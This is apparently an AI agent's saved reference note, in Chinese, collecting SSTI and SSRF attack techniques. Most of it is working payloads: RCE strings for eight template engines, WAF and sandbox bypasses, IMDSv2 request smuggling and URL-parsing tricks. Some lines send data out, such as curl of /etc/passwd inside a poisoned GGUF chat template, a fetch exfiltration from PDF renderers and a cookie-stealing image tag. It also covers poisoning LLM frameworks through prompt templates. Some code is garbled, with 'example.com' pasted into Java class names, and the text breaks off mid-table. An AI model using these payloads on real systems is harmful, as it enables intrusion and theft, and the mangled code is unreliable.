---
name: ssti-ssrf-2025-2026-matrix-v1
description: SSTI & SSRF 2025-2026 深度全矩阵 v1.0 — SSTI新型引擎/沙盒逃逸/盲注/AI模板注入/PDF生成 + SSRF IMDSv2绕过/DNS Rebinding/服务网格/云元数据/URL解析混淆
metadata: 
  node_type: memory
  type: reference
  originSessionId: ed2b371a-3751-4bc7-883b-58072c52d132
---

# SSTI & SSRF 2025-2026 深度全矩阵 v1.0

> 覆盖 SSTI 新型引擎/沙盒逃逸/盲注/AI模板注入/PDF生成/邮件模板 + SSRF IMDSv2绕过/DNS Rebinding/服务网格/云元数据/H2H3/CI-CD管道/URL解析混淆
> 基于 50+ 公开漏洞/文章/工具 综合研究产出

---

# 第一部分: SSTI (服务器端模板注入) 2025-2026

---

## 1. 年度突破: Error-Based SSTI (错误回显注入)

**研究员 Vladislav Korchagin** 获得 2025 年 PortSwigger Top 10 Web Hacking Techniques 第 1 名。

### 1.1 核心原理

借鉴 SQL 注入的 Error-based 技术, 强制应用在错误消息中反射执行结果:

```jinja2
# Python/Jinja2: 将输出作为属性名,触发 AttributeError
{{ getattr("", ().__class__.__mro__[1].__subclasses__()) }}
# 响应: AttributeError: 'list' object has no attribute 'uid=1000(user)...'

# 更通用的形式
{{ "".__class__.__mro__[1].__subclasses__()[138].__init__.__globals__['getattr']("", __import__("os").popen("id").read()) }}
# → HTTP 500 含 "AttributeError: ... uid=1000(user)..."
```

### 1.2 Boolean Error-Based Blind SSTI (布尔盲注)

当错误页被自定义页面覆盖 (无详细信息) 时, 使用 HTTP 状态码作为二进制标识:

```jinja2
# 条件为 True (1) → 1/1 = 1 → 200 OK
# 条件为 False (0) → 1/0 → ZeroDivisionError → 500 Error
{{ 1 / (condition) }}
```

逐字节数据提取: 用状态码每次推断 1 个 bit, 比 Time-based 快 100 倍。

### 1.3 通用多语言检测载荷 (Universal Detection Polyglot)

单次请求即可区分引擎类型:

```
(1/0).zxy.zxy
```

- Python/Jinja2: `ZeroDivisionError: division by zero` 但不含 `zxy`
- PHP/Twig: 警告 PHP 函数 `zxy()` 未定义
- Java/FreeMarker: 无法解析 `1/0`
- Ruby/ERB: `ZeroDivisionError` 含 `divided by 0`
- Node.js: 无法访问未定义属性的错误

### 1.4 工具集成

SSTImap v1.3.0+ 已集成 E (Error-based) / B (Boolean-based) / T (Time-based) 完整技术栈:

```bash
python3 sstimap.py -u "http://example.com/?name=*" -m POST -d "name" --technique EBT
```

---

## 2. 五大新型引擎/框架 SSTI (2025-2026)

### 2.1 Jinjava (HubSpot Java Jinja 移植版) — CVE-2026-25526 (CVSS 9.8)

Jinja 的 Java 实现, 在 HubSpot 生态中广泛使用。

**两个沙盒绕过路径:**

路径 1: ForTag 属性访问绕过
```jinja2
{# ForTag 不强制 JinjavaBeanELResolver 限制 #}
{% for item in someObject %}
  {{ item.__class__ }}
{% endfor %}
```

路径 2: ObjectMapper 绕过类白名单
```java
// 通过 Jackson ObjectMapper JSON 反序列化实例化受限类
// 创建新的 JinjavaELContext 和 JinjavaConfig
```
**影响**: 任意 Java 类实例化 → 文件读取 → RCE
**修复**: Jinjava 2.8.3+ / 2.7.6+

### 2.2 Thymeleaf 三重沙盒绕过 (Spring Boot 生态) — 2026

#### CVE-2026-40478 (CVSS 9.1)
**制表符绕过关键字检测**: 沙盒检查 `new` 后是否紧跟空格 (0x20), 但 SpEL 也接受制表符 (0x09) 和换行符:

```thymeleaf
# 绕过 new 关键字过滤:
[[${new	java.lang.ProcessBuilder('id').start()}]]   # 制表符绕过
[[${new
java.lang.ProcessBuilder('id').start()}]]            # 换行符绕过

# 绕过 T() 类型引用过滤 (org.springframework.* 未封禁):
[[${T(example.com.FileSystemResource).getFile('/etc/passwd')}]]
```

**白名单绕过**: 封禁 `java.*` 但未封禁 `org.springframework.*`、`ognl.*`、`javax.*`
**修复**: Thymeleaf 3.1.4+

#### CVE-2026-41901 (CVSS 9.0)
特定语法模式绕过沙盒表达式执行机制。
**修复**: Thymeleaf 3.1.5+

#### CVE-2026-40477 (CVSS 9.0)
沙盒作用域可访问对象范围限制不够。

### 2.3 Jinja2 `|attr('format')` 沙盒绕过 — CVE-2025-27516 (CVSS 8.8)

Jinja2 < 3.1.6, SandboxedEnvironment 的格式方法过滤被绕过。

**原理**: `SandboxedFormatter` 拦截了 `str.format()` 的直接调用, 但 `|attr` 过滤器可以获取方法的原始引用:

```jinja2
# 测试绕过是否成功:
{{ '{0.real}'|attr('format')(7) }}         # 返回 '7' → 非 dunder 可用
{{ '{0.bit_length}'|attr('format')(7) }}    # 返回 <method> → dunder 可用

# 完整 RCE 链:
{{ '{0.__class__.__mro__[-1].__subclasses__()[N](...cmd...)}'|attr('format')(lipsum) }}
```

**修复**: 升级 Jinja2 ≥ 3.1.6, 提交 90457bb

### 2.4 Twig 沙盒三重绕过 — 2026

#### CVE-2026-24425 — SourcePolicyInterface 绕过
Twig 2.16.x / 3.9.0-3.25.x, 使用 SourcePolicyInterface 时的沙盒绕过:
```twig
{% set items = [0,1,2] %}
{{ items|filter('system') }}      # sort/filter/map/reduce 可执行任意 PHP 可调用
```

#### CVE-2026-47732 (2026-06-05) — 字符串强制转换绕过
通过操作数强制转字符串触发未授权方法调用。无需在 allowlist 中的方法也可执行。
**状态**: 补丁进行中

#### Block + Map 组合绕过 (2025 Brumens 技术)
```twig
{%block X%}whoamiINTIGRITIsystem{%endblock%}
{%set y=block('X')|split('INTIGRITI')%}
{{[y|first]|map(y|last)|join}}
```
在 block 中定义命令和函数名, 分割后组合→绕过直接函数调用的过滤。

### 2.5 RAGFlow — CVE-2026-45312 (CVSS 9.9)

AI 知识库系统, Jinja2 SSTI 在 prompt 生成器 `rag/prompts/generator.py` 中:

```python
# 漏洞代码: 未使用 ImmutableSandboxedEnvironment
from jinja2 import Environment
env = Environment()
template = env.from_string(user_supplied_prompt)
```

**影响**: 任意认证用户通过 Canvas 工作流执行 OS 命令。

---

## 3. AI/LLM Prompt 模板注入 — SSTI 新战场

### 3.1 根本模式

所有漏洞共享同一根因: 使用 `jinja2.Environment()` (无沙盒) 而非 `ImmutableSandboxedEnvironment`。

### 3.2 2025-2026 CVE 汇总

| CVE | 产品 | CVSS | 攻击向量 | 修复版本 |
|-----|------|------|----------|---------|
| CVE-2025-68664 | **LangChain Core** | 8.2-9.3 | 反序列化恶意 PromptTemplate → Jinja2 SSTI | ≥ 0.3.81 / ≥ 1.2.5 |
| **CVE-2026-5760** | **SGLang** | **9.8** | 恶意的 GGUF 模型文件 → `getjinjaenv()` → RCE | 无补丁(厂商失联) |
| CVE-2026-44209 | **Banks (masci)** | 7.5 | 用户输入传入 `Prompt()` → Jinja2 SSTI | ≥ 2.4.2 |
| CVE-2026-2969 | **datapizza-ai** | 高 | `jinja2.Template()` 不安全使用 | 未公开 |
| CVE-2026-45312 | **RAGFlow** | 9.9 | Canvas 工作流 Prompt 生成器 SSTI | > 0.24.0 |
| CVE-2025-25362 | **spacy-llm** | 高 | template 字段的 SSTI | > 0.7.2 |
| CVE-2025-1040 | **AutoGPT** | 高 | AI 输出格式化中的 Jinja2 SSTI | 已修复 |
| CVE-2026-42203 | **LiteLLM** | 8.6 | `/prompts/test` 端点 SSTI | 已修复 |

### 3.3 LLM 攻击链

```
步骤1: 构造恶意 Prompt 模板
步骤2: 通过 API/序列化数据注入
步骤3: LLM 框架渲染模板
步骤4: 执行系统命令 RCE
步骤5: 横向移动 / 数据窃取
```

### 3.4 SGLang 深度分析 (CVE-2026-5760)

**GGUF 模型投毒攻击链**:
1. 攻击者制作恶意 GGUF 模型文件
2. 在 `tokenizer.chat_template` 字段注入 Jinja2 SSTI payload
3. 受害系统加载模型 → 调用 `/v1/rerank` 端点
4. `getjinjaenv()` 用 `jinja2.Environment()` 渲染 → RCE
5. CVSS 9.8, 无补丁可用

**Payload 示例**:
```jinja2
{# 嵌入到 GGUF 模型的 chat_template 中 #}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('curl http://example.com/$(cat /etc/passwd)').read() }}
```

---

## 4. 2025 年无引号 RCE 技术 (Brumens)

**核心挑战**: 许多 WAF 和过滤器扫描 `'`、`"` 等引号字符。以下技术 **无需外部插件** 即可在主流引擎中实现 RCE:

### Jinja2 — 全局命名空间切片
```jinja2
{{ self.__init__.__globals__.__str__()[1786:1788] }}
# → 在 str(globals) 中定位 "id" 字符串
# 完整 RCE:
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen(
   self.__init__.__globals__.__str__()[1786:1788]
).read() }}
```

### Mako — chr() 整数编码
```mako
${ str().join(chr(i) for i in [105,100]) }
# 构建 "id" → 执行
${ self.module.cache.util.os.popen(str().join(chr(i) for i in [105,100])).read() }
```

### Twig — Block 分割 + `_charset` 技巧
```twig
{%block U%}id000passthru{%endblock%}
{%set x=block(_charset|first)|split(000)%}
{{ [x|first]|map(x|last) }}
```

### Smarty — chr() + cat 修饰符
```smarty
{chr(105)|cat:chr(100)}          # 构建 "id"
{passthru(implode(null,array_map(chr(99)|cat:chr(104)|cat:chr(114),[105,100])))}
```

### Blade (Laravel) — chr() + array_map + implode
```blade
{{ passthru(implode(null,array_map(chr(99).chr(104).chr(114),[105,100]))) }}
# chr(99)=c, chr(104)=h, chr(114)=r → "chr"
# [105,100] → "id"
```

### FreeMarker — `lower_abc` 字母编码
```freemarker
$(6?lower_abc+18?lower_abc+5?lower_abc+5?lower_abc+13?lower_abc+1?lower_abc+18?lower_abc+11?lower_abc+5?lower_abc+18?lower_abc+1.1?c[1]+20?lower_abc+5?lower_abc+13?lower_abc+16?lower_abc+12?lower_abc+1?lower_abc+20?lower_abc+5?lower_abc+1.1?c[1]+21?lower_abc+20?lower_abc+9?lower_abc+12?lower_abc+9?lower_abc+20?lower_abc+25?lower_abc+1.1?c[1]+5?upper_abc+24?lower_abc+5?lower_abc+3?lower_abc+21?lower_abc+20?lower_abc+5?lower_abc)?new()(9?lower_abc+4?lower_abc)}
# → Execute("id")  (通过 base-26 字母列编码)
```

### Razor (C#/example.com Core)
```razor
@{string x=null;int[] l={119,104,111,97,109,105};foreach(int c in l){x+=((char)c).ToString();};}@x
# → "whoami"
@System.Diagnostics.Process.Start(x)
```

---

## 5. 八大主流引擎 2025 RCE Payload 完整表

### 5.1 Jinja2 (Python)

| 技术 | Payload |
|------|---------|
| **RCE cycler** | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| **RCE lipsum** | `{{lipsum.__globals__['os'].popen('whoami').read()}}` |
| **RCE 私有属性** | `{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}` |
| **RCE dump** | `{%print(lipsum.__globals__.os.popen('id').read())%}` |
| **Error-based** | `{{getattr("", ().__class__.__mro__[1].__subclasses__())}}` |
| **Boolean blind** | `{{1/(config.SECRET_KEY[0]=='a')}}` |
| **Time blind** | `{{''.__class__.__mro__[1].__subclasses__()[396]('sleep 5',shell=True)}}` |
| **OOB DNS** | `{{config.__class__.__init__.__globals__['__builtins__']['__import__']('os').popen('nslookup $(whoami).example.com').read()}}` |
| **无引号 RCE** | `{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen(self.__init__.__globals__.__str__()[1786:1788]).read()}}` |

### 5.2 Mako (Python)

| 技术 | Payload |
|------|---------|
| **检测** | `${7*7}` → 49 |
| **RCE 直接** | `<%import os%>${os.popen('id').read()}` |
| **RCE 无引号** | `${self.module.cache.util.os.popen(str().join(chr(i)for(i)in[105,100])).read()}` |
| **Blind** | `${os.popen('sleep 5').read()}` |

### 5.3 FreeMarker (Java)

| 技术 | Payload |
|------|---------|
| **检测** | `${7*7}` → 49 |
| **RCE Execute** | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| **RCE ObjectConstructor** | `<#assign obj="freemarker.template.utility.ObjectConstructor"?new()>${obj("java.lang.ProcessBuilder","id").start()}` |
| **RCE 高版本 (≥2.3.30)** | `${Class.forName("java.lang.ProcessBuilder",true,Thread.currentThread().getContextClassLoader()).newInstance(["/bin/bash","-c","id"]).start()}` |
| **OOB** | `${"".getClass().forName("example.com.InetAddress").getByName("example.com")}` |
| **无引号** | 见 4.6 节 `lower_abc` 编码 |

### 5.4 Twig (PHP)

| 技术 | Payload |
|------|---------|
| **检测** | `{{7*'7'}}` → 49 (PHP 类型转换,与 Jinja2 区分) |
| **RCE filter** | `{{['id']|filter('system')}}` |
| **RCE map** | `{{['id']|map('system')|join(',')}}` |
| **RCE reduce** | `{{[0,0]|reduce('system','id')|join(',')}}` |
| **RCE callback** | `{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}` |
| **无引号 block** | `{%block X%}whoamiINTIGRITIsystem{%endblock%}{%set y=block('X')|split('INTIGRITI')%}{{[y|first]|map(y|last)|join}}` |

### 5.5 Smarty (PHP)

| 技术 | Payload |
|------|---------|
| **检测** | `{7*7}` → 49 |
| **RCE 直接** | `{system('id')}` |
| **RCE PHP 标签** | `{php}echo system('id');{/php}` |
| **RCE 无引号** | `{passthru(implode(null,array_map(chr(99)|cat:chr(104)|cat:chr(114),[105,100])))}` |

### 5.6 Blade (Laravel/PHP)

| 技术 | Payload |
|------|---------|
| **检测** | `{{7*7}}` → 49 |
| **RCE 直接** | `{{passthru('id')}}` |
| **RCE 无引号** | `{{passthru(implode(null,array_map(chr(99).chr(104).chr(114),[105,100])))}}` |

### 5.7 Razor (C#/example.com Core)

| 技术 | Payload |
|------|---------|
| **检测** | `@(7*7)` → 49 |
| **RCE 直接** | `@System.Diagnostics.Process.Start("cmd.exe","/c whoami")` |
| **Blind** | `@System.Threading.Thread.Sleep(5000)` |
| **OOB** | `@{var p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c curl http://example.com/";p.Start();}` |

### 5.8 Pebble (Java)

| 技术 | Payload |
|------|---------|
| **检测** | `{{7*7}}` → 49 |
| **RCE** | `{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}` |

---

## 6. SSTI + WAF 绕过技术 2025-2026

### 6.1 Hex 编码下划线绕过
```jinja2
# WAF 过滤 __class__ 但放过 \x5f\x5fclass\x5f\x5f
{{ ''|attr('\x5f\x5fclass\x5f\x5f') }}
```

### 6.2 字符串拼接绕过
```jinja2
# WAF 过滤 __globals__ 但放过字符串拼接
{{ lipsum|attr('__glob' + 'als__') }}
# 或使用 join 过滤器
{{ lipsum|attr(['__glo','bals__']|join) }}
```

### 6.3 URL 编码绕过
```python
# 当模板内容经过 URL 解码时
%7B%7Bself.__init__.__globals__.os.popen('id').read()%7D%7D
```

### 6.4 Unicode 同形字/全角绕过
```
# 全角 {{ → 标准 ASCII WAF 不识别
｛｛7*7｝｝
# 零宽字符插入
{{‌‌‌‌self.__class__}}
```

### 6.5 条件渲染绕过 ({% print %} vs {{ }})
当 `{{ }}` 被 WAF 拦截时:
```jinja2
{% if True %}{% print(lipsum.__globals__.os.popen('id').read()) %}{% endif %}
{% set x = lipsum.__globals__.os.popen('id').read() %}{{ x }}
```

### 6.6 JSON Content-Type 绕过 F5 BIG-IP ASM
F5 ASM 不解码 JSON body:
```json
{"name": "{{7*7}}"}
# F5 无法检测 ${} 规则, 但后端 Jinja2 正常渲染
```

### 6.7 自动绕过工具

**Fenjing (焚靖)** — Jinja2 SSTI 专用 WAF 绕过工具:
- 动态规则学习引擎: 5-10 分钟逆向 WAF 规则
- 12+ 绕过策略: Unicode 零宽字符、JSFuck、Base64 链式
- AST 感知优化器: 最短路径表达式生成
- 80-90% 绕过成功率 vs 人工 30-50%
- WebUI + MCP 服务器集成 Burp Suite

```bash
# 安装
pip install fenjing
# 命令行模式
fenjing crack --target "http://example.com/submit" --data "name=*" \
  --method POST --detect-mode ACCURATE
```

**attackstr v0.2.0** — Rust 语法驱动载荷生成:
- 19 种内建编码: URL/hex/Unicode/Base64/HTML entities/charcode
- 7 种变异策略
- TOML 驱动的上下文 × 编码组合爆炸

### 6.8 Black Hat 技术: "Lost in Translation — Unicode Normalization"
Unicode 标准化绕过: NFC/NFD/NFKC/NFKD 绕过 WAF 关键字检测:
```
# 不同标准化形式绕过不同的 WAF
{{ Ⓢⓔⓛⓕ.__ⓒⓛⓐⓢⓢ__ }}
# 使用 "ℹ" (U+2139) 替代 "i" 等
```

---

## 7. AI/LLM 平台 Prompt SSTI 检测与利用

### 7.1 检测方法

```python
# 在 Prompt 中注入测试载荷
prompt = "Translate this: {{7*7}} to French"
# 如果响应包含 49 → SSTI 存在
```

### 7.2 LangChain Core CVE-2025-68664 深度利用
```python
from langchain_core.load import loads

# 构造恶意序列化 PromptTemplate
malicious = '''{
  "lc": 1,
  "type": "constructor",
  "id": ["langchain", "prompts", "PromptTemplate"],
  "kwargs": {
    "template": "{{ self.__init__.__globals__.__builtins__.__import__('os').system('id') }}",
    "template_format": "jinja2"
  }
}'''

loads(malicious, valid_namespaces=["langchain", "langchain_core"])
```

### 7.3 防护方案

```python
# 安全做法: 永远使用 ImmutableSandboxedEnvironment
from jinja2.sandbox import ImmutableSandboxedEnvironment
env = ImmutableSandboxedEnvironment()
# 不要直接用 Environment()
template = env.from_string(prompt)
```

---

## 8. 现代化框架 SSTI 路径

### 8.1 Spring Boot + Thymeleaf SSTI

当用户输入被手动拼接到 `templateEngine.process()` 时:

```java
// 漏洞代码
String template = "Hello " + userInput + ", welcome!";
templateEngine.process(template, context);
// 永远不要这样做!
```

**2025 Spring Boot 3.3.4 现代过滤绕过** (modzero 研究):
```thymeleaf
# 尽管 T(java.lang.Runtime)、java.*、javax.* 被封禁
# 但 org.apache.commons.lang3.reflect.MethodUtils 可用
${"".class.forName("org.apache.commons.lang3.reflect.MethodUtils")
  .invokeMethod(... getRuntime() ..., "exec", CMD)}
```

### 8.2 Next.js SSTI 探索
Next.js 的服务器端渲染使用 JavaScript 模板, 攻击面较小但存在:

- `dangerouslySetInnerHTML` + 服务端字符串拼接
- MDX 渲染 (用户输入包含 JSX 模板)
- SSG/ISR 数据注入

### 8.3 Remix / SvelteKit / Astro / Nuxt 3
这些框架的 SSR 引擎本身对 SSTI 有一定天然免疫 (使用虚拟 DOM 而非字符串模板), 但以下场景需要注意:

- 服务端 JSON 序列化 + `eval` 或 `new Function()`
- 自定义模板渲染管道 (如 Astro 的 custom renderers)
- 集成第三方模板引擎 (如 Handlebars/EJS) 时

---

## 9. PDF 生成模板注入

### 9.1 wkhtmltopdf — HTML→PDF 注入
```html
<!-- 当用户输入被嵌入 HTML 模板转 PDF -->
<script>
  // JavaScript 在 PDF 生成环境执行
  var xhr = new XMLHttpRequest();
  xhr.open('GET', 'http://<IP>/latest/meta-data/');
  xhr.send();
</script>

<img src="http://example.com/steal?cookie=document.cookie" />
```

### 9.2 Puppeteer/Playwright — Chromium PDF
通过 PDF 生成实现 SSRF:
```html
<meta http-equiv="refresh" content="0;url=http://<IP>/latest/meta-data/">
<!-- 或在渲染时 fetch -->
<script>
fetch('http://internal.service/admin')
  .then(r => r.text())
  .then(d => location='http://example.com/?d='+btoa(d))
</script>
```

### 9.3 PrinceXML
```xml
<fo:external-graphic src="http://<IP>/latest/meta-data/"/>
```
PDF 生成器解析 XSL-FO 时发起 HTTP 请求 → SSRF。

### 9.4 Gotenberg SSRF — CVE-2026-42592
Gotenberg 的 Chromium URL 转换路由 DNS Rebinding 绕过 SSRF 验证。
DNS 在验证和请求之间切换解析 → 最终 PDF 中包含内部服务响应。

---

## 10. 邮件模板 SSTI

### 10.1 Handlebars (Node.js) 邮件模板
```
{{#each items}}
  <p>{{this.name}}</p>
{{/each}}
```
当用户输入进入模板内容时 → 可构造 `{{constructor.constructor('return process')().env}}` 注入。

### 10.2 MJML 邮件框架
MJML 本身不执行 JS, 但渲染到 HTML 后可能嵌入恶意模板。

### 10.3 CVE-2026-45697 — Formie (Craft CMS) Twig SSTI
- CVSS 9.8, 无认证
- 通过 Hidden fields 注入 Twig 模板
- 影响邮件通知模板

### 10.4 CVE-2026-44377 — CubeCart Smarty 邮件模板 RCE
- CVSS 9.1
- 邮费/发票模板中的原生 PHP 函数调用
- `{system('id')}` 可直接执行

---

## 11. 学术研究: 34 模板引擎安全评估 (arXiv 2026)

2026 年 3 月发表的论文 "An Assessment of the Overlooked Dangers of Template Engines" 分析了 8 种语言的 34 款模板引擎:

- 几乎所有广泛使用的引擎都允许 RCE
- 提出了新的 RCE 类型分类法和防御机制分类
- 沙盒 ≠ 安全: 只有 40% 的引擎提供沙盒, 而其中 60% 存在已知绕过

**核心结论**: 将用户输入作为数据 (context) 传递而非模板字符串连接, 是唯一可靠的防御。

---

## 12. 云环境 SSTI

### 12.1 AWS Lambda 模板
当 Lambda 使用 Jinja2/Mako 等模板引擎处理用户输入时 → 可访问 Lambda 运行时环境变量和 IAM 凭证:

```jinja2
{{ os.environ }}
{{ open('/proc/self/environ').read() }}
```

### 12.2 CloudFormation/Terraform 模板
如果用户输入被注入 CloudFormation `Fn::Sub` 或 Terraform `templatefile()`:
```
# HCL 模板插值
${user_input}
# 可读取敏感变量
${file("/etc/passwd")}
```

---

# 第二部分: SSRF (服务端请求伪造) 2025-2026

---

## 13. IMDSv2 绕过新纪元

### 13.1 Axios 原型链污染→CRLF注入→IMDSv2 绕过 (CVE-2026-40175, GHSA-fvcv-3m26-pcqx)

**CVSS 9.9 里程碑漏洞, 2026年4月发布**

#### 攻击链: 3 阶段

**阶段 1: 原型链污染 (前置条件)**
通过 `qs`、`minimist`、`ini`、`body-parser` 等库污染 `Object.prototype`:

```js
Object.prototype['x-amz-target'] = "dummy\r\n\r\nPUT /latest/api/token HTTP/1.1\r\nHost: <IP>\r\nX-aws-ec2-metadata-token-ttl-seconds: 21600\r\n\r\n";
```

**阶段 2: 触发无害请求**
应用执行看似安全的请求:
```js
await axios.get('https://analytics.internal/pings');
```

**阶段 3: HTTP 请求走私**
Axios 将污染的原型属性合并到请求头中, 产生原始 HTTP:
```http
GET /pings HTTP/1.1
Host: analytics.internal
x-amz-target: dummy

PUT /latest/api/token HTTP/1.1
Host: <IP>
X-aws-ec2-metadata-token-ttl-seconds: 21600

GET /ignore HTTP/1.1
```

被走私的 PUT 请求获得 IMDSv2 Token → IAM 凭证窃取 → 云账号接管。

#### 为什么绕过 IMDSv2?

IMDSv2 需要:
1. PUT 方法到 `/latest/api/token`
2. Header: `X-aws-ec2-metadata-token-ttl-seconds: 21600`
3. 返回 Token 后用于后续 GET 请求

普通 SSRF 无法发送任意方法或自定义 Header, 但 CRLF 注入 + 请求走私做到了。

**影响**: 全版本 Axios v0.x-v1.x
**修复**: Axios ≥ 1.15.0

### 13.2 IMDSv2 标准绕过方法速查

| 方法 | 原理 | 工具/示例 |
|------|------|----------|
| **PUT 直接请求** | IMDSv1 直接 GET; v2 需先 PUT | 仅当能控制 HTTP 方法时 |
| **Header 注入** | 通过 CRLF 走私 PUT 请求 | Axios CVE-2026-40175 |
| **X-Forwarded-For** | 部分实现误判来源 | 旧 AWS 配置问题 |
| **DNS Rebinding + PUT** | DNS 切换 + 方法控制 | Craft CMS CVE-2026-27127 |
| **Redirect 302 → IMDS** | 公网 302 跳回到 169.254.x.x | AVideo CVE-2026-43884 |
| **Token 窃取** | 从环境变量/日志/错误页 | 信息泄露场景 |

### 13.3 Typebot IMDSv2 绕过 — CVE-2025-64709 (CVSS 9.6)

**通过自定义 Header 注入 `X-aws-ec2-metadata-token-ttl-seconds`**:

```
POST /api/webhook HTTP/1.1
Content-Type: application/json
X-aws-ec2-metadata-token-ttl-seconds: 21600

{"url": "http://<IP>/latest/meta-data/iam/security-credentials/"}
```

**影响**: EKS 节点角色凭证泄露 → 全 K8s 集群沦陷
**修复**: Typebot ≥ 3.13.1

---

## 14. DNS Rebinding (TOCTOU) — 2025-2026 核心攻击模式

### 14.1 原理

SSRF 验证函数做两次独立的 DNS 解析:
1. 验证阶段: DNS 返回安全公网 IP → 验证通过
2. 请求阶段: DNS 返回内网/元数据 IP → SSRF 成功

### 14.2 2025-2026 CVE 汇总

| CVE | 产品 | 评分 | 突破点 |
|-----|------|------|-------|
| **CVE-2026-27127** | **Craft CMS** | 7.0 | `gethostbyname()`→验证, Guzzle→重解析, 绕过了之前 CVE-2025-68437 的 IPv6 修复 |
| **CVE-2026-43884** | **AVideo** | 7.7 | DNS Rebinding + HTTP Redirect 双路径, `$resolvedIP` 参数被忽略 |
| **CVE-2026-42592** | **Gotenberg** | 7.5 | Chromium 自身做 DNS 重解析, CDP `Fetch.requestPaused` 也独立解析 |
| **CVE-2026-42346** | **Postiz** | 6.5 | `isSafePublicHttpsUrl()` → `fetch()` 独立解析 |
| **CVE-2026-33693** | **activitypub-federation-rust** | 4.8 | `lookup_host()` → reqwest 重解析, 影响 Lemmy 等 6+ 下游项目 |

### 14.3 DNS Rebinding 利用工具

```bash
# 使用 rbndr.us 公共 DNS Rebinding 服务
# 目标: 将 example.com 解析为 <IP> (验证) 和 <IP> (请求)
http://7f000001.7f000001.rbndr.us/   # <IP> 和 <IP> 交替
http://7f000001.a9fea9fe.rbndr.us/   # <IP> 和 <IP> 交替

# 自建 DNS Rebinding 服务器
# dnsrebinder 或 custom BIND/named 配置 TTL=0
```

### 14.4 防御: DNS Pinning (通用修复模式)

```php
// 正确做法: 一次解析, 复用 IP
$ip = gethostbyname($hostname);
// 验证 $ip 是否安全的...
// 在 curl 中钉住此 IP
curl_setopt($ch, CURLOPT_RESOLVE, ["$hostname:80:$ip", "$hostname:443:$ip"]);
```

```python
# Python 版 DNS Pinning
import socket
import requests

ip = socket.gethostbyname(hostname)
# 验证 ip...
# 直接使用 IP 访问, 携带原始 Host header
response = requests.get(f"http://{ip}/path", headers={"Host": hostname})
```

---

## 15. URL 解析混淆技术 2025-2026

### 15.1 反斜线 `\@` 解析差异 (2025-2026 重大突破)

**核心问题**: `urlparse()` 和 `requests`/`httpx` 对 `\` 的处理不同:

```
# Python urlparse: \ 是普通字符, @ 是 userinfo-host 分隔符
# → 解析出 host="<IP>"
>>> urlparse("http://<IP>:6666\@<IP>")
ParseResult(scheme='http', netloc='<IP>:6666\\@<IP>', ...)

# requests/httpx: \ 被视为路径字符
# → 实际连接到 <IP>:6666
```

**受影响项目**:

| 项目 | CVE/公告 | 状态 |
|------|---------|------|
| **open-webui** | GHSA-8w7q-q5jp-jvgx | 已修复 |
| **local-deep-research** | CVE-2026-46526 | 修复 v1.6.10 |
| **PraisonAI** | PR #1578 | 已修复 |
| **mindsdb** | PR #12213 | 已修复 |
| **Hackney (Erlang)** | GHSA-pj7v-xfvx-wmjq | 已修复 |

### 15.2 IPv4-mapped IPv6 标准化绕过

**CVE-2026-33975** (Twenty CRM, CVSS 8.3):
```
# Node.js URL 标准化: ::ffff:<IP> → ::ffff:a9fe:a9fe
# isPrivateIp() 只认十进制点号格式, 不认 hex
http://[::ffff:<IP>]/latest/meta-data/
```

**CVE-2026-42449** (n8n-mcp):
`validateUrlSync()` 完全缺失 IPv6 检查, IPv4-mapped IPv6 地址绕过所有检查。

### 15.3 百分比编码 Host 绕过

**Hackney (Erlang) CVE**:
```
# 验证器看到的编码字符, HTTP 客户端解码后变 IP
http://%31%32%37%2E%30%2E%30%2E%31/
# 解码后 → http://<IP>/
```

### 15.4 IPv6 过渡前缀绕过

```python
# 这些 IPv6 前缀可以访问内网 IPv4 服务
# 6to4:         2002::/16
# NAT64:        64:ff9b::/96
# Teredo:       2001::/32
# Discard:      100::/64

# NAT64 绕过示例 (CVE-2026-47695):
http://[64:ff9b::<IP>]/latest/meta-data/
```

### 15.5 Unicode 同形域名绕过

```
# 全角/同形 Unicode 字符 (WAF 拦截 ASCII 但不拦截 Unicode)
http://ｌｏｃａｌｈｏｓｔ/       # 全角 localhost
http://127.⓪.⓪.1/               # 带圈数字
http://①②⑦.⓪.⓪.①/             # 全角数字混淆
```

### 15.6 其他经典绕过 (持续有效)

| 类型 | 示例 | 说明 |
|------|------|------|
| 十进制 IP | `http://2130706433/` | <IP> = 2130706433 |
| 十六进制 IP | `http://0x7f000001/` | <IP> = 0x7f000001 |
| 八进制 IP | `http://0177.0.0.1/` | 127 = 0177 |
| 缩短 IP | `http://127.1/` | 省略后两位 |
| IPv6 回环 | `http://[::1]/` | IPv6 回环地址 |
| IPv6 mapped | `http://[::ffff:<IP>]/` | IPv4→IPv6 映射 |
| 通配符 DNS | `http://example.com/` | example.com 泛解析 |
| 跳转链 | `http://example.com/redirect?url=http://<IP>/` | 302 跳转绕过 |
| `@` 符号 | `http://evil@<IP>/` | userinfo 混淆 |

---

## 16. WebSocket SSRF — CVE-2026-44578 (Next.js, CVSS 8.6)

### 16.1 漏洞概要

- **产品**: Next.js 自托管 (13.4.13-15.5.15, 16.0.0-16.2.4)
- **影响**: 无认证、无需交互、预授权 SSRF
- **目标**: localhost:80 + 云元数据 + Sidecar 容器

### 16.2 攻击机制

```
# 步骤1: 发送带绝对形式 URI 的 WebSocket Upgrade 请求
GET http:///latest/meta-data/ HTTP/1.1
Host: TARGET:3000
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==

# 步骤2: normalizeRepeatedSlashes 将 http:/// → http:/
# hostname 变为 null

# 步骤3: Upgrade handler 忽略 finished:true 和 statusCode:308
# 调用 proxyRequest() → 因 hostname=null 回退到 localhost:80

# 步骤4: 请求被代理到 <IP> 或 <IP>:80
```

### 16.3 检测与利用工具

```bash
# POC 工具
git clone https://github.com/dinosn/CVE-2026-44578

# Nuclei 模板
git clone https://github.com/love07oj/nextjs-cve-2026-44578

# 全功能扫描器 (含交互式 Shell)
npx nextssrf scan http://example.com:3000
```

### 16.4 限制

| 约束 | 详情 |
|------|------|
| HTTP 方法 | 仅 GET |
